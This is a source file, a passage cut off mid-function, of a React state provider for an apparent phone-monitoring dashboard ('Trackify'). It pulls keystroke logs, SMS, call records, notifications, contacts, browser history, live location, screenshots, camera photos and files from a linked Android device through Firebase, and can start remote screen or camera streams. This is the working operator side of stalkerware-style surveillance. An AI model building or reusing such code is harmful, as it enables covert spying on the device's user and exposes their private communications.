import { createContext, useCallback, useContext, useEffect, useMemo, useRef, useState } from 'react'
import {
  auth,
  authWebRtc,
  authSync,
  authMedia,
  rtdbDefault,
  rtdbSync,
  rtdbWebRtc,
  rtdbMedia,
  firestoreDefault,
  firestoreSync,
  firestoreMedia,
  ref, onValue, get, set, child, push, rtdbQuery, orderByChild, endAt,
  doc, onSnapshot, collection, query, orderBy, limit, setDoc, deleteDoc, where, getCountFromServer, writeBatch,
  signInAnonymously,
  HOSTINGER_BASE_URL,
} from '../config/firebase'

const AppContext = createContext(null)

const THEME_KEY = 'trackify.theme'
const SIDEBAR_KEY = 'trackify.sidebarCollapsed'
const DEVICE_KEY = 'trackify.activeDevice'
const AUTH_KEY = 'trackify.authenticated'

function getInitialTheme() {
  if (typeof window === 'undefined') return 'hacker'
  const stored = window.localStorage.getItem(THEME_KEY)
  if (['cyber', 'hacker', 'dark'].includes(stored)) return stored
  return 'hacker'
}

function getInitialBool(key, fallback = false) {
  if (typeof window === 'undefined') return fallback
  const stored = window.localStorage.getItem(key)
  return stored === null ? fallback : stored === 'true'
}

export function AppProvider({ children }) {
  const [theme, setThemeState] = useState(getInitialTheme)
  const [sidebarCollapsed, setSidebarCollapsed] = useState(() => getInitialBool(SIDEBAR_KEY, false))
  const [mobileNavOpen, setMobileNavOpen] = useState(false)
  const [commandPaletteOpen, setCommandPaletteOpen] = useState(false)
  
  const [isAuthenticated, setIsAuthenticated] = useState(() => getInitialBool(AUTH_KEY, false))
  
  const [activeDeviceId, setActiveDeviceIdState] = useState(
    () => (typeof window !== 'undefined' && window.localStorage.getItem(DEVICE_KEY)) || '',
  )
  
  const [devices, setDevices] = useState([])
  const [hostingerToken, setHostingerToken] = useState('')
  
  // Real-time synchronization states
  const [deviceInfo, setDeviceInfo] = useState(null)
  const [deviceStatus, setDeviceStatus] = useState(null)
  const [liveLocation, setLiveLocation] = useState({ latitude: 12.9716, longitude: 77.5946, speed: 0, accuracy: 0, timestamp: 0 })
  const [calls, setCalls] = useState([])
  const [messages, setMessages] = useState([])
  const [instantMessages, setInstantMessages] = useState([])
  const [blockedNumbers, setBlockedNumbers] = useState([])
  const [apps, setApps] = useState([])
  const [keylogs, setKeylogs] = useState([])
  const [browserHistory, setBrowserHistory] = useState([])
  const [alerts, setAlerts] = useState([])
  const [screenshots, setScreenshots] = useState([])
  const [capturedPhotos, setCapturedPhotos] = useState([])
  const pictures = useMemo(() => {
    return [...screenshots, ...capturedPhotos].sort((a, b) => b.capturedAt - a.capturedAt)
  }, [screenshots, capturedPhotos])
  const [files, setFiles] = useState([])
  const [contacts, setContacts] = useState([])
  const [blockedApps, setBlockedApps] = useState([])
  const [commandResults, setCommandResults] = useState({})
  const [isStreamActive, setIsStreamActive] = useState(false)
  const [streamType, setStreamType] = useState('screen')
  const [activeCall, setActiveCall] = useState(null)
  
  const [fileDownloadUrl, setFileDownloadUrl] = useState(null)
  const [fileDownloadError, setFileDownloadError] = useState(null)
  const [isDownloadingFile, setIsDownloadingFile] = useState(false)
  const [filePreviewData, setFilePreviewData] = useState(null)
  const [isPreviewLoading, setIsPreviewLoading] = useState(false)
  
  // Data Retention and Cleanup States
  const [retentionSettings, setRetentionSettings] = useState({
    period: '3',
    lastCleanup: 0,
    nextCleanup: 0,
    storageUsedBytes: 0,
    storageUsedHuman: '0 B',
    expiredRecordsCount: 0,
    expiredDetail: { files: 0, watch_history: 0, reports: 0, calls: 0, sms: 0, notifications: 0 }
  })
  const [cleanupLogs, setCleanupLogs] = useState([])
  const [isCleaningUp, setIsCleaningUp] = useState(false)
  const [cleanupStatus, setCleanupStatus] = useState('idle')
  
  const [toasts, setToasts] = useState([])
  const toastSeq = useRef(0)

  // Apply theme to <html> and persist.
  useEffect(() => {
    const root = document.documentElement
    root.classList.remove('theme-cyber', 'theme-hacker', 'theme-dark', 'dark', 'light')
    root.classList.add(`theme-${theme}`)
    if (theme === 'cyber' || theme === 'hacker' || theme === 'dark') {
      root.classList.add('dark')
    }
    root.style.colorScheme = 'dark'
    window.localStorage.setItem(THEME_KEY, theme)
  }, [theme])

  useEffect(() => {
    window.localStorage.setItem(SIDEBAR_KEY, String(sidebarCollapsed))
  }, [sidebarCollapsed])

  useEffect(() => {
    if (activeDeviceId) {
      window.localStorage.setItem(DEVICE_KEY, activeDeviceId)
    }
  }, [activeDeviceId])

  useEffect(() => {
    window.localStorage.setItem(AUTH_KEY, String(isAuthenticated))
  }, [isAuthenticated])

  // Global Ctrl/Cmd+K to toggle command palette.
  useEffect(() => {
    function onKey(e) {
      if ((e.metaKey || e.ctrlKey) && e.key.toLowerCase() === 'k') {
        e.preventDefault()
        setCommandPaletteOpen((v) => !v)
      }
      if (e.key === 'Escape') setCommandPaletteOpen(false)
    }
    window.addEventListener('keydown', onKey)
    return () => window.removeEventListener('keydown', onKey)
  }, [])

  const setTheme = useCallback((t) => setThemeState(t), [])
  const toggleTheme = useCallback(() => setThemeState((t) => {
    if (t === 'cyber') return 'hacker'
    if (t === 'hacker') return 'dark'
    return 'cyber'
  }), [])
  const toggleSidebar = useCallback(() => setSidebarCollapsed((v) => !v), [])
  const setActiveDeviceId = useCallback((id) => setActiveDeviceIdState(id), [])

  const removeToast = useCallback((id) => {
    setToasts((list) => list.filter((t) => t.id !== id))
  }, [])

  const addToast = useCallback(
    ({ title, message, type = 'info', duration = 4000 }) => {
      const id = ++toastSeq.current
      setToasts((list) => [...list, { id, title, message, type }])
      if (duration) setTimeout(() => removeToast(id), duration)
      return id
    },
    [removeToast],
  )

  // Firebase anonymous authentication
  useEffect(() => {
    if (!isAuthenticated) return
    
    const appsToAuth = [
      { name: 'Default Shard', auth: auth },
      { name: 'WebRTC Shard', auth: authWebRtc },
      { name: 'Sync Shard', auth: authSync },
      { name: 'Media Shard', auth: authMedia }
    ]

    appsToAuth.forEach(({ name, auth: authInstance }) => {
      signInAnonymously(authInstance)
        .then(() => {
          console.log(`Authenticated anonymously to ${name}`)
        })
        .catch((error) => {
          console.error(`Firebase auth failed for ${name}:`, error)
          addToast({ type: 'rose', title: 'Connection Error', message: `Could not authenticate with ${name} database.` })
        })
    })
  }, [isAuthenticated, addToast])

  // Listen to linked devices
  useEffect(() => {
    if (!isAuthenticated) return
    const devicesRef = ref(rtdbDefault, 'devices')
    const unsubscribe = onValue(devicesRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val()
        const list = Object.entries(val).map(([id, data]) => ({
          id,
          name: data.deviceName || id,
          model: data.deviceName || 'Android Device',
          osVersion: data.androidVersion || 'Android',
          lastActive: data.lastSync || Date.now(),
        }))
        setDevices(list)
        if (list.length > 0) {
          const hasRealDevice = list.some(d => d.id === activeDeviceId)
          if (!activeDeviceId || !hasRealDevice) {
            setActiveDeviceIdState(list[0].id)
          }
        }
      }
    })
    return () => unsubscribe()
  }, [isAuthenticated, activeDeviceId])

  // Listen to selected device logs
  useEffect(() => {
    if (!isAuthenticated || !activeDeviceId) return

    // 1. Hostinger Token fetch
    const fetchToken = async () => {
      try {
        const pairSecretSnap = await get(ref(rtdbDefault, `devices/${activeDeviceId}/pairSecret`))
        const pairSecret = pairSecretSnap.val() || ""

        const res = await fetch(`${HOSTINGER_BASE_URL}/register_device.php`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            device_uuid: activeDeviceId,
            device_name: "WebDashboard",
            pair_secret: pairSecret
          })
        })
        if (res.ok) {
          const text = await res.text()
          const match = text.match(/['"]?token['"]?\s*:\s*['"]?([^'"]+)['"]/)
          if (match && match[1]) {
            setHostingerToken(match[1])
          }
        }
      } catch (err) {
        console.error("Failed fetching Hostinger token:", err)
      }
    }
    fetchToken()

    // 2. Telemetry Listeners
    // A. RTDB status info (battery, presence, charging, network)
    const statusRef = ref(rtdbDefault, `status/${activeDeviceId}`)
    const unsubStatus = onValue(statusRef, (snap) => {
      if (snap.exists()) {
        const data = snap.val()
        setDeviceStatus({
          state: data.state || 'offline',
          batteryLevel: data.batteryLevel || 0,
          isCharging: data.isCharging || false,
          networkType: data.networkType || 'N/A',
          lastSeen: data.lastSeen || 0,
          detailedSpecs: data.detailedSpecs || {},
          permissions: data.permissions || {},
          assembleMode: data.assembleMode || false
        })
      }
    })

    // B. RTDB location
    const locRef = ref(rtdbDefault, `live_locations/${activeDeviceId}`)
    const unsubLoc = onValue(locRef, (snap) => {
      if (snap.exists()) {
        const data = snap.val()
        const lat = parseFloat(data.lat)
        const lng = parseFloat(data.lng)
        console.log(`[Firebase Location Update] Device: ${activeDeviceId} -> Raw Lat: ${data.lat}, Raw Lng: ${data.lng} | Parsed: ${lat}, ${lng}`)
        setLiveLocation({
          latitude: !isNaN(lat) && lat !== 0 ? lat : 12.9716,
          longitude: !isNaN(lng) && lng !== 0 ? lng : 77.5946,
          speed: parseFloat(data.speed) || 0,
          accuracy: parseFloat(data.accuracy) || 0,
          timestamp: data.timestamp || Date.now()
        })
      }
    })

    // C. Firestore Calls
    const callsCol = collection(firestoreSync, 'devices', activeDeviceId, 'calls')
    const callsQuery = query(callsCol, orderBy('date', 'desc'), limit(100))
    const unsubCalls = onSnapshot(callsQuery, (snap) => {
      const list = snap.docs.map(doc => {
        const val = doc.data()
        return {
          id: doc.id,
          type: (val.type || 'incoming').toLowerCase(),
          name: val.name || 'Unknown',
          number: val.number || '',
          duration: parseInt(val.duration) || 0,
          date: val.date ? new Date(val.date).toISOString() : new Date().toISOString(),
          address: val.address || 'GPS Tracked',
          hostingerFileId: val.hostingerFileId || null
        }
      })
      setCalls(list)
    })

    // D. Firestore SMS
    const smsCol = collection(firestoreSync, 'devices', activeDeviceId, 'sms')
    const smsQuery = query(smsCol, orderBy('date', 'desc'), limit(100))
    const unsubSms = onSnapshot(smsQuery, (snap) => {
      const list = snap.docs.map(doc => {
        const val = doc.data()
        return {
          id: doc.id,
          type: (val.type || 'received').toLowerCase() === 'incoming' ? 'received' : 'sent',
          name: val.name || 'Unknown',
          number: val.number || '',
          message: val.message || '',
          date: val.date ? new Date(val.date).toISOString() : new Date().toISOString(),
          timestamp: val.date || Date.now()
        }
      })
      setMessages(list)
    })

    // D2. Firestore Notifications (Instant Messages)
    const notificationsCol = collection(firestoreSync, 'devices', activeDeviceId, 'notifications')
    const notificationsQuery = query(notificationsCol, orderBy('timestamp', 'desc'), limit(200))
    const unsubNotifications = onSnapshot(notificationsQuery, (snap) => {
      const list = snap.docs.map(doc => {
        const val = doc.data()
        return {
          id: doc.id,
          appName: val.appName || '',
          packageName: val.packageName || '',
          title: val.title || '',
          text: val.text || '',
          sender: val.sender || val.title || 'Unknown',
          timestamp: val.timestamp || Date.now(),
          receivedAt: val.receivedAt || Date.now()
        }
      })
      setInstantMessages(list)
    })

    // E. Firestore App Blocking list
    const blockingAppsRef = doc(firestoreSync, 'devices', activeDeviceId, 'blocking', 'apps')
    const unsubAppsBlock = onSnapshot(blockingAppsRef, (docSnap) => {
      const blockedPackages = docSnap.exists() ? (docSnap.data().packages || []) : []
      setBlockedApps(blockedPackages)
    })

    // Apps Snapshot
    const appsCol = collection(firestoreSync, 'devices', activeDeviceId, 'apps')
    const unsubApps = onSnapshot(appsCol, (snap) => {
      const list = snap.docs.map(doc => {
        const val = doc.data()
        return {
          name: val.name || '',
          packageName: val.packageName || '',
          category: val.category || 'App',
          usageTime: 'Active',
          isBlocked: false // will merge with blocking
        }
      })
      setApps(list)
    })

    // F. Keylogger (RTDB sync)
    const keylogsRef = ref(rtdbSync, `keylogs/${activeDeviceId}`)
    const unsubKeylogs = onValue(keylogsRef, (snap) => {
      if (snap.exists()) {
        const list = Object.entries(snap.val()).map(([id, data]) => ({
          id,
          app: data.app || '',
          packageName: data.packageName || '',
          text: data.text || '',
          timestamp: data.timestamp || Date.now()
        })).sort((a,b) => b.timestamp - a.timestamp)
        setKeylogs(list)
      } else {
        setKeylogs([])
      }
    })

    // G. Browser history (RTDB Sync)
    const historyRef = ref(rtdbSync, `browser_history/${activeDeviceId}`)
    const unsubHistory = onValue(historyRef, (snap) => {
      if (snap.exists()) {
        const val = snap.val()
        const list = Object.entries(val).map(([timestamp, data]) => {
          const title = data.title || ''
          const category = title.includes('Search:') ? 'Search' : (data.category || 'Web')
          return {
            id: timestamp,
            url: data.url || '',
            title: title,
            category: category,
            timestamp: data.timestamp || parseInt(timestamp) || Date.now(),
            date: data.date || ''
          }
        }).sort((a, b) => b.timestamp - a.timestamp)
        setBrowserHistory(list)
      } else {
        setBrowserHistory([])
      }
    })

    // H. Alerts (RTDB sync)
    const alertsRef = ref(rtdbSync, `alerts/${activeDeviceId}`)
    const unsubAlerts = onValue(alertsRef, (snap) => {
      if (snap.exists()) {
        const list = Object.entries(snap.val()).map(([id, data]) => ({
          id,
          type: data.type || 'info',
          title: data.title || 'Alert',
          detail: data.detail || '',
          severity: data.severity || 'info',
          timestamp: data.timestamp || Date.now(),
          read: data.read || false
        })).sort((a,b) => b.timestamp - a.timestamp)
        setAlerts(list)
      } else {
        setAlerts([])
      }
    })

    // I. Pictures & Screenshots (RTDB media)
    const screenshotsRef = ref(rtdbMedia, `screenshots/${activeDeviceId}`)
    const unsubScreenshots = onValue(screenshotsRef, (snap) => {
      if (snap.exists()) {
        const list = Object.entries(snap.val()).map(([id, data]) => ({
          id,
          name: data.name || '',
          hostingerFileId: data.hostingerFileId || null,
          data: data.data || null,
          capturedAt: data.capturedAt || Date.now()
        }))
        setScreenshots(list)
      } else {
        setScreenshots([])
      }
    })

    const capturedPhotosRef = ref(rtdbMedia, `captured_photos/${activeDeviceId}`)
    const unsubCapturedPhotos = onValue(capturedPhotosRef, (snap) => {
      if (snap.exists()) {
        const list = Object.entries(snap.val()).map(([id, data]) => ({
          id,
          name: data.name || '',
          hostingerFileId: data.hostingerFileId || null,
          data: data.data || null,
          capturedAt: data.capturedAt || Date.now()
        }))
        setCapturedPhotos(list)
      } else {
        setCapturedPhotos([])
      }
    })

    // J. Call Block list (Firestore sync)
    const blockedCol = doc(firestoreSync, 'devices', activeDeviceId, 'blocking', 'calls')
    const unsubBlocked = onSnapshot(blockedCol, (docSnap) => {
      if (docSnap.exists()) {
        const list = (docSnap.data().numbers || []).map(item => ({
          id: item.id || '',
          number: item.number || '',
          type: item.type || 'Incoming',
          date: item.date || '',
          blocked: item.blocked || true
        }))
        setBlockedNumbers(list)
      } else {
        setBlockedNumbers([])
      }
    })

    // K. Files Explorer items (RTDB Media files list)
    const filesRef = ref(rtdbMedia, `files/${activeDeviceId}`)
    const unsubFiles = onValue(filesRef, (snap) => {
      if (snap.exists()) {
        const items = snap.child("items").val() || {}
        const list = Object.entries(items).map(([id, data]) => ({
          id,
          name: data.name || '',
          path: data.path || '',
          relPath: data.relPath || '',
          dir: data.dir || '/',
          size: data.size || 0,
          ext: data.ext || '',
          mime: data.mime || '',
          type: data.type || 'File',
          date: data.date || Date.now(),
          hostingerFileId: data.hostingerFileId || null
        }))
        setFiles(list)
      } else {
        setFiles([])
      }
    })

    // L. Firestore Contacts
    const contactsCol = collection(firestoreSync, 'devices', activeDeviceId, 'contacts')
    const contactsQuery = query(contactsCol, orderBy('name'), limit(200))
    const unsubContacts = onSnapshot(contactsQuery, (snap) => {
      const list = snap.docs.map(doc => {
        const val = doc.data()
        return {
          id: doc.id,
          name: val.name || 'Unknown',
          number: val.number || '',
          email: val.email || '',
          company: val.company || '',
          calls: val.calls || 0,
          messages: val.messages || 0,
          lastContacted: val.lastContacted || '',
          favorite: val.favorite || false,
          blocked: val.blocked || false
        }
      })
      setContacts(list)
    })

    // M. Command Results (RTDB default)
    const resultsRef = ref(rtdbDefault, `command_results/${activeDeviceId}`)
    const unsubResults = onValue(resultsRef, (snap) => {
      if (snap.exists()) {
        setCommandResults(snap.val() || {})
      } else {
        setCommandResults({})
      }
    })

    // N. WebRTC stream command state listener (RTDB WebRTC)
    const streamRef = ref(rtdbWebRtc, `commands/${activeDeviceId}/stream`)
    const unsubStream = onValue(streamRef, (snap) => {
      if (snap.exists()) {
        const val = snap.val()
        setIsStreamActive(val.active || false)
        setStreamType(val.type || 'screen')
      } else {
        setIsStreamActive(false)
        setStreamType('screen')
      }
    })

    // O. Active call listener (RTDB default — live call state from child agent)
    const activeCallRef = ref(rtdbDefault, `status/${activeDeviceId}/activeCall`)
    const unsubActiveCall = onValue(activeCallRef, (snap) => {
      setActiveCall(snap.exists() ? snap.val() : null)
    })

    return () => {
      unsubStatus()
      unsubLoc()
      unsubCalls()
      unsubSms()
      unsubNotifications()
      unsubApps()
      unsubKeylogs()
      unsubHistory()
      unsubAlerts()
      unsubScreenshots()
      unsubCapturedPhotos()
      unsubBlocked()
      unsubFiles()
      unsubContacts()
      unsubAppsBlock()
      unsubResults()
      unsubStream()
      unsubActiveCall()
    }
  }, [isAuthenticated, activeDeviceId])

  // Reset explorer download/preview states when device changes
  useEffect(() => {
    setFileDownloadUrl(null)
    setFileDownloadError(null)
    setIsDownloadingFile(false)
    setFilePreviewData(null)
    setIsPreviewLoading(false)
    setInstantMessages([])
  }, [activeDeviceId])

  const fetchRetentionSettings = useCallback(async () => {
    if (!hostingerToken) return
    try {
      const res = await fetch(`${HOSTINGER_BASE_URL}/cleanup.php`, {
        headers: { 'Authorization': `Bearer ${hostingerToken}` }
      })
      if (res.ok) {
        const data = await res.json()
        if (data.status === 'success') {
          let fbExpiredCount = 0
          let fbExpiredDetail = { calls: 0, sms: 0, notifications: 0 }

          if (data.retention_period !== 'never' && activeDeviceId) {
            const retentionDays = parseInt(data.retention_period)
            const cutoffTime = Date.now() - (retentionDays * 86400000)
            const cutoffIso = new Date(cutoffTime).toISOString()

            try {
              const callsCol = collection(firestoreSync, 'devices', activeDeviceId, 'calls')
              const callsCountSnap = await getCountFromServer(query(callsCol, where('date', '<', cutoffIso)))
              fbExpiredDetail.calls = callsCountSnap.data().count
              fbExpiredCount += fbExpiredDetail.calls

              const smsCol = collection(firestoreSync, 'devices', activeDeviceId, 'sms')
              const smsCountSnap = await getCountFromServer(query(smsCol, where('date', '<', cutoffIso)))
              fbExpiredDetail.sms = smsCountSnap.data().count
              fbExpiredCount += fbExpiredDetail.sms

              const notificationsCol = collection(firestoreSync, 'devices', activeDeviceId, 'notifications')
              const notifsCountSnap = await getCountFromServer(query(notificationsCol, where('timestamp', '<', cutoffTime)))
              fbExpiredDetail.notifications = notifsCountSnap.data().count
              fbExpiredCount += fbExpiredDetail.notifications
            } catch (e) {
              console.error("Error fetching Firestore expired counts:", e)
            }
          }

          setRetentionSettings({
            period: data.retention_period,
            lastCleanup: data.last_cleanup_time * 1000,
            nextCleanup: data.next_cleanup_time * 1000,
            storageUsedBytes: data.storage_used_bytes,
            storageUsedHuman: data.storage_used_human,
            expiredRecordsCount: data.expired_records_count + fbExpiredCount,
            expiredDetail: {
              files: data.expired_detail?.files || 0,
              watch_history: data.expired_detail?.watch_history || 0,
              reports: data.expired_detail?.reports || 0,
              calls: fbExpiredDetail.calls,
              sms: fbExpiredDetail.sms,
              notifications: fbExpiredDetail.notifications
            }
          })
        }
      }
    } catch (err) {
      console.error("Failed fetching retention settings/stats:", err)
    }
  }, [hostingerToken, activeDeviceId, firestoreSync])

  const updateRetentionSettings = useCallback(async (period) => {
    if (!hostingerToken) return false
    try {
      const res = await fetch(`${HOSTINGER_BASE_URL}/cleanup.php`, {
        method: 'PUT',
        headers: {
          'Content-Type': 'application/json',
          'Authorization': `Bearer ${hostingerToken}`
        },
        body: JSON.stringify({ retention_period: period })
      })
      if (res.ok) {
        const data = await res.json()
        if (data.status === 'success') {
          addToast({ type: 'success', title: 'Settings Updated', message: `Data retention set to ${period === 'never' ? 'Never' : period + ' days'}` })
          await fetchRetentionSettings()
          return true
        }
      }
      return false
    } catch (err) {
      console.error("Failed updating retention setting:", err)
      addToast({ type: 'rose', title: 'Error', message: 'Failed to save retention period.' })
      return false
    }
  }, [hostingerToken, fetchRetentionSettings, addToast])

  const runDataCleanup = useCallback(async () => {
    if (!hostingerToken || !activeDeviceId) return false
    
    setIsCleaningUp(true)
    setCleanupStatus('cleaning')
    setCleanupLogs(["Initializing RIZWIQ cleanup system..."])
    const startMs = Date.now()
    const logs = []
    
    const pushLog = (msg) => {
      logs.push(msg)
      setCleanupLogs([...logs])
    }
    
    pushLog(`[1/4] Starting automatic data cleanup at ${new Date().toLocaleString()}`)
    pushLog(`Target Device: ${activeDeviceId}`)
    
    try {
      const currentPeriod = retentionSettings.period
      if (currentPeriod === 'never') {
        pushLog("Data retention period is set to 'Never'. Skipping deletion of expired data.")
        setIsCleaningUp(false)
        setCleanupStatus('success')
        return true
      }
      
      const retentionDays = parseInt(currentPeriod)
      const cutoffTime = Date.now() - (retentionDays * 86400000)
      const cutoffIso = new Date(cutoffTime).toISOString()
      
      pushLog(`Retaining last ${retentionDays} day(s) of telemetry data. Cutoff: ${new Date(cutoffTime).toLocaleString()}`)
      
      // --- 2. Clean up Firestore ---
      pushLog("[2/4] Initializing Firestore logs cleanup...")
      
      // A. Calls
      try {
        const callsCol = collection(firestoreSync, 'devices', activeDeviceId, 'calls')
        const q = query(callsCol, where('date', '<', cutoffIso))
        const snap = await getDocs(q)
        if (snap.size > 0) {
          const batch = writeBatch(firestoreSync)
          snap.docs.forEach(doc => batch.delete(doc.ref))
          await batch.commit()
          pushLog(`Firestore: Deleted ${snap.size} call log records.`)
        } else {
          pushLog("Firestore: No expired call logs found.")
        }
      } catch (err) {
        pushLog(`Firestore warning (calls): ${err.message}`)
      }
      
      // B. SMS
      try {
        const smsCol = collection(firestoreSync, 'devices', activeDeviceId, 'sms')
        const q = query(smsCol, where('date', '<', cutoffIso))
        const snap = await getDocs(q)
        if (snap.size > 0) {
          const batch = writeBatch(firestoreSync)
          snap.docs.forEach(doc => batch.delete(doc.ref))
          await batch.commit()
          pushLog(`Firestore: Deleted ${snap.size} SMS log records.`)
        } else {
          pushLog("Firestore: No expired SMS logs found.")
        }
      } catch (err) {
        pushLog(`Firestore warning (sms): ${err.message}`)
      }
      
      // C. Notifications
      try {
        const notifsCol = collection(firestoreSync, 'devices', activeDeviceId, 'notifications')
        const q = query(notifsCol, where('timestamp', '<', cutoffTime))
        const snap = await getDocs(q)
        if (snap.size > 0) {
          const batch = writeBatch(firestoreSync)
          snap.docs.forEach(doc => batch.delete(doc.ref))
          await batch.commit()
          pushLog(`Firestore: Deleted ${snap.size} notification logs.`)
        } else {
          pushLog("Firestore: No expired notification logs found.")
        }
      } catch (err) {
        pushLog(`Firestore warning (notifications): ${err.message}`)
      }

      // D. Installed app snapshots & contacts backups (if device inactive)
      try {
        const devStatusSnap = await get(ref(rtdbDefault, `status/${activeDeviceId}`))
        const lastSync = devStatusSnap.exists() ? (devStatusSnap.val().lastSeen || 0) : 0
        if (lastSync > 0 && lastSync < cutoffTime) {
          pushLog(`Device has been inactive since ${new Date(lastSync).toLocaleString()}. Cleaning up static snapshot backups...`)
          
          // delete apps
          const appsCol = collection(firestoreSync, 'devices', activeDeviceId, 'apps')
          const appsSnap = await getDocs(appsCol)
          if (appsSnap.size > 0) {
            const batch = writeBatch(firestoreSync)
            appsSnap.docs.forEach(doc => batch.delete(doc.ref))
            await batch.commit()
            pushLog(`Firestore: Cleaned up ${appsSnap.size} installed app snapshot records.`)
          }
          
          // delete contacts
          const contactsCol = collection(firestoreSync, 'devices', activeDeviceId, 'contacts')
          const contactsSnap = await getDocs(contactsCol)
          if (contactsSnap.size > 0) {
            const batch = writeBatch(firestoreSync)
            contactsSnap.docs.forEach(doc => batch.delete(doc.ref))
            await batch.commit()
            pushLog(`Firestore: Cleaned up ${contactsSnap.size} contact backup records.`)
          }
        }
      } catch (err) {
        pushLog(`Firestore warning (snapshots): ${err.message}`)
      }

      // --- 3. Clean up Realtime Database ---
      pushLog("[3/4] Initializing Realtime Database logs cleanup...")
      
      const rtdbPruning = async (database, basePath, timeKey) => {
        try {
          const pathRef = ref(database, `${basePath}/${activeDeviceId}`)
          const q = rtdbQuery(pathRef, orderByChild(timeKey), endAt(cutoffTime))
          const snap = await get(q)
          if (snap.exists()) {
            const updates = {}
            let count = 0
            snap.forEach(childSnap => {
              updates[childSnap.key] = null
              count++
            })
            await set(ref(database, `${basePath}/${activeDeviceId}`), updates)
            return count
          }
          return 0
        } catch (err) {
          pushLog(`RTDB warning (${basePath}): ${err.message}`)
          return 0
        }
      }

      // A. Keylogs
      const keylogsDel = await rtdbPruning(rtdbSync, 'keylogs', 'timestamp')
      if (keylogsDel > 0) pushLog(`RTDB: Deleted ${keylogsDel} keylogger records.`)
      
      // B. Browser History (keys are timestamps)
      try {
        const historyRef = ref(rtdbSync, `browser_history/${activeDeviceId}`)
        const snap = await get(historyRef)
        if (snap.exists()) {
          const updates = {}
          let count = 0
          snap.forEach(childSnap => {
            const timestamp = childSnap.val().timestamp || parseInt(childSnap.key)
            if (timestamp && timestamp < cutoffTime) {
              updates[childSnap.key] = null
              count++
            }
          })
          if (count > 0) {
            await set(historyRef, updates)
            pushLog(`RTDB: Deleted ${count} browser history records.`)
          }
        }
      } catch (err) {
        pushLog(`RTDB warning (browser_history): ${err.message}`)
      }

      // C. Alerts
      const alertsDel = await rtdbPruning(rtdbSync, 'alerts', 'timestamp')
      if (alertsDel > 0) pushLog(`RTDB: Deleted ${alertsDel} system alert records.`)

      // D. Screenshots, Photos, Files (RTDB media metadata)
      const mediaPrune = async (path, timeKey) => {
        try {
          const mediaRef = ref(rtdbMedia, `${path}/${activeDeviceId}`)
          const snap = await get(mediaRef)
          if (snap.exists()) {
            const updates = {}
            let count = 0
            snap.forEach(childSnap => {
              const val = childSnap.val()
              const timeVal = val[timeKey] || Date.now()
              if (timeVal < cutoffTime) {
                updates[childSnap.key] = null
                count++
              }
            })
            if (count > 0) {
              await set(mediaRef, updates)
              pushLog(`RTDB Media: Deindexed ${count} expired ${path} metadata entries.`)
            }
          }
        } catch (err) {
          pushLog(`RTDB Media warning (${path}): ${err.message}`)
        }
      }
      
      await mediaPrune('screenshots', 'capturedAt')
      await mediaPrune('captured_photos', 'capturedAt')
      
      try {
        const filesItemsRef = ref(rtdbMedia, `files/${activeDeviceId}/items`)
        const snap = await get(filesItemsRef)
        if (snap.exists()) {
          const updates = {}
          let count = 0
          snap.forEach(childSnap => {
            const dateVal = childSnap.val().date || Date.now()
            if (dateVal < cutoffTime) {
              updates[childSnap.key] = null
              count++
            }
          })
          if (count > 0) {
            await set(filesItemsRef, updates)
            pushLog(`RTDB Media: Deindexed ${count} expired files metadata.`)
          }
        }
      } catch (err) {
        pushLog(`RTDB Media warning (files): ${err.message}`)
      }

      // --- 4. Clean up Hostinger (MySQL and physical uploads folder) ---
      pushLog("[4/4] Triggering Hostinger MySQL database & files cleanup API...")
      const response = await fetch(`${HOSTINGER_BASE_URL}/cleanup.php`, {
        method: 'POST',
        headers: { 'Authorization': `Bearer ${hostingerToken}` }
      })
      
      if (response.ok) {
        const result = await response.json()
        if (result.status === 'success') {
          pushLog(`Hostinger: Cleanup complete!`)
          if (result.logs && Array.isArray(result.logs)) {
            result.logs.forEach(l => pushLog(`  > ${l}`))
          }
          pushLog(`Hostinger Space Reclaimed: ${result.space_reclaimed_human}`)
        } else {
          pushLog(`Hostinger Failed: ${result.message}`)
          setCleanupStatus('error')
        }
      } else {
        pushLog(`Hostinger connection failed: HTTP ${response.status}`)
        setCleanupStatus('error')
      }

      const totalDuration = ((Date.now() - startMs) / 1000).toFixed(2)
      pushLog(`Cleanup process complete! Total duration: ${totalDuration} seconds.`)
      
      setCleanupStatus('success')
      setIsCleaningUp(false)
      await fetchRetentionSettings()
      return true
      
    } catch (err) {
      pushLog(`CRITICAL ERROR during cleanup execution: ${err.message}`)
      setCleanupStatus('error')
      setIsCleaningUp(false)
      return false
    }
  }, [hostingerToken, activeDeviceId, retentionSettings.period, firestoreSync, firestoreMedia, rtdbSync, rtdbMedia, rtdbDefault, addToast, fetchRetentionSettings])

  // Scheduled background cleanup check
  useEffect(() => {
    if (!isAuthenticated || !hostingerToken || !activeDeviceId || !retentionSettings.nextCleanup) return
    
    const nextCleanupTime = retentionSettings.nextCleanup
    if (nextCleanupTime > 0 && Date.now() > nextCleanupTime) {
      console.log("[Auto-Scheduler] Current time exceeds next cleanup time. Executing daily cleanup background task...");
      runDataCleanup().then((success) => {
        if (success) {
          addToast({
            type: 'success',
            title: 'Auto Cleanup Complete',
            message: 'Daily scheduled data retention cleanup ran successfully in the background.'
          })
        }
      })
    }
  }, [isAuthenticated, hostingerToken, activeDeviceId, retentionSettings.nextCleanup, runDataCleanup, addToast])

  // Fetch initial retention settings
  useEffect(() => {
    if (isAuthenticated && hostingerToken && activeDeviceId) {
      fetchRetentionSettings()
    }
  }, [isAuthenticated, hostingerToken, activeDeviceId, fetchRetentionSettings])

  // Listen to file download URL status changes
  useEffect(() => {
    if (!isAuthenticated || !activeDeviceId || !isDownloadingFile) return
    const statusRef = ref(rtdbMedia, `status/${activeDeviceId}/fileExplorer/downloadUrl`)
    const unsubscribe = onValue(statusRef, (snap) => {
      if (snap.exists()) {
        const val = snap.val()
        if (val.url) {
          setFileDownloadUrl(val.url)
          setIsDownloadingFile(false)
          // Clean up status node so subsequent requests don't read stale state
          set(statusRef, null)
        } else if (val.error) {
          setFileDownloadError(val.error)
          setIsDownloadingFile(false)
          set(statusRef, null)
        }
      }
    })
    return () => unsubscribe()
  }, [isAuthenticated, activeDeviceId, isDownloadingFile])

  // Listen to file preview data status changes
  useEffect(() => {
    if (!isAuthenticated || !activeDeviceId || !isPreviewLoading) return
    const statusRef = ref(rtdbMedia, `status/${activeDeviceId}/fileExplorer/previewData`)
    const unsubscribe = onValue(statusRef, (snap) => {
      if (snap.exists()) {
        const val = snap.val()
        if (val.type) {
          setFilePreviewData(val)
